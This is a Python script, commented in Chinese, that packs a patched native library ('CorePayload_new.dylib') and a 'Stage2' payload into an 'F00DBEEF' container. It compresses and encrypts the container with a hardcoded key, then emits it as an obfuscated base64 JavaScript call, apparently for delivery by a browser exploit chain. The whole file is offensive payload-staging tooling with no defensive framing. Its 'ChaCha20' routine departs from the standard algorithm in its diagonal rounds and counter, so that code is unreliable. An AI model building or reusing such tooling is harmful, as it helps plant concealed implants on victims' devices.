#!/usr/bin/env python3
"""
pack_f00dbeeef.py: 把 CorePayload_new.dylib + 原始 Stage2 打包到 F00DBEEF 容器

流程：
  1. 读取 payload.bin (原始 F00DBEEF)
  2. 读取 CorePayload_new.dylib (补丁后的)
  3. 重组 F00DBEEF: entry0=new dylib, entry1=original
  4. LZMA 压缩
  5. ChaCha20 加密
  6. Base64 → window["qbrdr"]("...")
"""
import lzma
import sys
import struct
import base64
from pathlib import Path

# ChaCha20 实现（20轮）
def chacha20_encrypt(data, key, nonce):
    def quarter_round(s, a, b, c, d):
        s[a] = (s[a] + s[b]) & 0xFFFFFFFF
        s[d] = ((s[d] ^ s[a]) << 16 | (s[d] ^ s[a]) >> 16) & 0xFFFFFFFF
        s[c] = (s[c] + s[d]) & 0xFFFFFFFF
        s[b] = ((s[b] ^ s[c]) << 12 | (s[b] ^ s[c]) >> 20) & 0xFFFFFFFF
        s[a] = (s[a] + s[b]) & 0xFFFFFFFF
        s[d] = ((s[d] ^ s[a]) << 8 | (s[d] ^ s[a]) >> 24) & 0xFFFFFFFF
        s[c] = (s[c] + s[d]) & 0xFFFFFFFF
        s[b] = ((s[b] ^ s[c]) << 7 | (s[b] ^ s[c]) >> 25) & 0xFFFFFFFF

    # 初始化状态
    state = [0]*16
    state[0:4] = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
    state[4:12] = list(struct.unpack('<8I', key))
    state[12] = 0
    state[13] = 0
    state[14:16] = list(struct.unpack('<2I', nonce))

    out = bytearray()
    for block_num in range(0, len(data), 64):
        s = state.copy()
        s[12] = block_num & 0xFFFFFFFF
        s[13] = (block_num >> 32) & 0xFFFFFFFF
        
        working = s.copy()
        for _ in range(10):
            # Column rounds
            for i in [0, 4, 8, 12]:
                quarter_round(working, i, i+4, i+8, i+12)
            # Diagonal rounds
            for i in [0, 5, 10, 15]:
                quarter_round(working, i, (i+1)%16, (i+2)%16, (i+3)%16)
        
        keystream = struct.pack('<16I', *[(working[i]+s[i]) & 0xFFFFFFFF for i in range(16)])
        
        chunk = data[block_num:block_num+64]
        out.extend(b^k for b, k in zip(chunk, keystream))
    
    return bytes(out)


def make_f00dbeeef(entries):
    """Build F00DBEEF container"""
    body = b""
    for f1, f2, data in entries:
        entry = struct.pack('<III', f1, f2, len(data)) + data
        body += entry
    return b'\xF0\x0D\xBE\xEF' + struct.pack('<I', len(entries)) + body


def main():
    if len(sys.argv) < 4:
        print("Usage: pack_f00dbeeef.py <payload.bin> <patched.dylib> <output.js>")
        print()
        print("  payload.bin    - Original F00DBEEF payload (contains Stage2)")
        print("  patched.dylib  - Patched CorePayload_new.dylib")
        print("  output.js      - Output JavaScript file")
        sys.exit(1)

    KEY = bytes.fromhex("a1cfc122350d103d50d31c9083b0927f125f0973e4266d49bdf94153e1653b15")
    NONCE = b'\x00' * 8

    payload = Path(sys.argv[1]).read_bytes()
    patched = Path(sys.argv[2]).read_bytes()

    print(f"Payload: {len(payload)} bytes")
    print(f"Patched: {len(patched)} bytes")

    # 重组 F00DBEEF 容器
    # entry0: 新的 CorePayload (补丁后)
    # entry1: 原始 Stage2 (保持不变)
    entries = [
        (0x00010000, 0x00000003, patched),    # entry0: CorePayload_new
        (0x00010000, 0x00000003, payload),    # entry1: Stage2
    ]

    container = make_f00dbeeef(entries)
    print(f"Container: {len(container)} bytes")

    # LZMA 压缩
    compressed = lzma.compress(container, format=lzma.FORMAT_ALONE, filters=[
        {"id": lzma.FILTER_LZMA1, "preset": 6, "dict_size": 65536}
    ])
    print(f"Compressed: {len(compressed)} bytes")

    # ChaCha20 加密
    encrypted = chacha20_encrypt(compressed, KEY, NONCE)
    print(f"Encrypted: {len(encrypted)} bytes")

    # Base64 编码
    encoded = base64.b64encode(encrypted).decode("ascii")

    # 输出
    out_path = Path(sys.argv[3])
    out_path.write_text(f'window["qbrdr"]("{encoded}");\n', encoding="utf-8")
    print(f"\nOutput: {out_path} ({len(encoded)} bytes base64)")


if __name__ == "__main__":
    main()
